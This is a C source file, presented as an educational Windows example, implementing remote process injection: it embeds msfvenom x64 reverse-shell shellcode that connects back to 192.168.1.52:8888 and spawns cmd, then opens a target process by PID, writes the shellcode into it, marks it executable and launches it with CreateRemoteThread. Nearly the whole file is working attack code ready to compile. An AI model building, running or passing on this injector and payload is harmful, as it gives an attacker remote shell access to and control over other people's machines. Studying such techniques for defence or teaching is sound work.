/*
 * Remote Process Injection - Windows educational example.
 *
 * Opens a target process, allocates RW memory in it, copies the example
 * x64 reverse-shell shellcode (msfvenom, connects to 192.168.1.52:8888),
 * switches the memory to RX and starts a remote thread.
 *
 * Build:  gcc -Wall -Wextra -o inject rpi.c
 * Usage:  ./inject.exe <PID>
 *
 * Requires a matching process architecture and sufficient privileges.
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* Example x64 shellcode (reverse shell, msfvenom). */
static const unsigned char shellcode[] = {
    "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
    "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
    "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
    "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
    "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
    "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
    "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
    "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
    "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
    "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
    "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
    "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
    "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
    "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
    "\x12\xe9\x57\xff\xff\xff\x5d\x49\xbe\x77\x73\x32\x5f\x33"
    "\x32\x00\x00\x41\x56\x49\x89\xe6\x48\x81\xec\xa0\x01\x00"
    "\x00\x49\x89\xe5\x49\xbc\x02\x00\x22\xb8\xc0\xa8\x01\x34"
    "\x41\x54\x49\x89\xe4\x4c\x89\xf1\x41\xba\x4c\x77\x26\x07"
    "\xff\xd5\x4c\x89\xea\x68\x01\x01\x00\x00\x59\x41\xba\x29"
    "\x80\x6b\x00\xff\xd5\x50\x50\x4d\x31\xc9\x4d\x31\xc0\x48"
    "\xff\xc0\x48\x89\xc2\x48\xff\xc0\x48\x89\xc1\x41\xba\xea"
    "\x0f\xdf\xe0\xff\xd5\x48\x89\xc7\x6a\x10\x41\x58\x4c\x89"
    "\xe2\x48\x89\xf9\x41\xba\x99\xa5\x74\x61\xff\xd5\x48\x81"
    "\xc4\x40\x02\x00\x00\x49\xb8\x63\x6d\x64\x00\x00\x00\x00"
    "\x00\x41\x50\x41\x50\x48\x89\xe2\x57\x57\x57\x4d\x31\xc0"
    "\x6a\x0d\x59\x41\x50\xe2\xfc\x66\xc7\x44\x24\x54\x01\x01"
    "\x48\x8d\x44\x24\x18\xc6\x00\x68\x48\x89\xe6\x56\x50\x41"
    "\x50\x41\x50\x41\x50\x49\xff\xc0\x41\x50\x49\xff\xc8\x4d"
    "\x89\xc1\x4c\x89\xc1\x41\xba\x79\xcc\x3f\x86\xff\xd5\x48"
    "\x31\xd2\x48\xff\xca\x8b\x0e\x41\xba\x08\x87\x1d\x60\xff"
    "\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd\x9d\xff\xd5"
    "\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
    "\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5"
};

int main(int argc, char **argv)
{
    DWORD pid;
    char *end = NULL;
    unsigned long parsed;
    HANDLE hProcess = NULL;
    HANDLE hThread = NULL;
    void *exec_mem = NULL;
    SIZE_T shellcode_size = sizeof(shellcode);
    DWORD oldProtect = 0;
    SIZE_T written = 0;

    if (argc != 2) {
        fprintf(stderr, "usage: %s <PID>\n", argv[0]);
        return 1;
    }
    parsed = strtoul(argv[1], &end, 10);
    if (end == argv[1] || *end != '\0' || parsed == 0 || parsed > 0xFFFFFFFFul) {
        fprintf(stderr, "invalid PID: %s\n", argv[1]);
        return 1;
    }
    pid = (DWORD)parsed;

    hProcess = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                               PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
                           FALSE, pid);
    if (hProcess == NULL) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed: %lu\n",
                (unsigned long)pid, (unsigned long)GetLastError());
        return 1;
    }

    exec_mem = VirtualAllocEx(hProcess, NULL, shellcode_size,
                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (exec_mem == NULL) {
        fprintf(stderr, "[-] VirtualAllocEx failed: %lu\n", (unsigned long)GetLastError());
        goto cleanup;
    }

    if (!WriteProcessMemory(hProcess, exec_mem, shellcode, shellcode_size, &written) ||
        written != shellcode_size) {
        fprintf(stderr, "[-] WriteProcessMemory failed: %lu\n", (unsigned long)GetLastError());
        goto cleanup;
    }

    if (!VirtualProtectEx(hProcess, exec_mem, shellcode_size, PAGE_EXECUTE_READ, &oldProtect)) {
        fprintf(stderr, "[-] VirtualProtectEx failed: %lu\n", (unsigned long)GetLastError());
        goto cleanup;
    }

    hThread = CreateRemoteThread(hProcess, NULL, 0,
                                 (LPTHREAD_START_ROUTINE)exec_mem, NULL, 0, NULL);
    if (hThread == NULL) {
        fprintf(stderr, "[-] CreateRemoteThread failed: %lu\n", (unsigned long)GetLastError());
        goto cleanup;
    }

    WaitForSingleObject(hThread, 2000);

cleanup:
    if (hThread != NULL) {
        CloseHandle(hThread);
    }
    if (exec_mem != NULL) {
        VirtualFreeEx(hProcess, exec_mem, 0, MEM_RELEASE);
    }
    if (hProcess != NULL) {
        CloseHandle(hProcess);
    }
    return (hThread != NULL) ? 0 : 1;
}
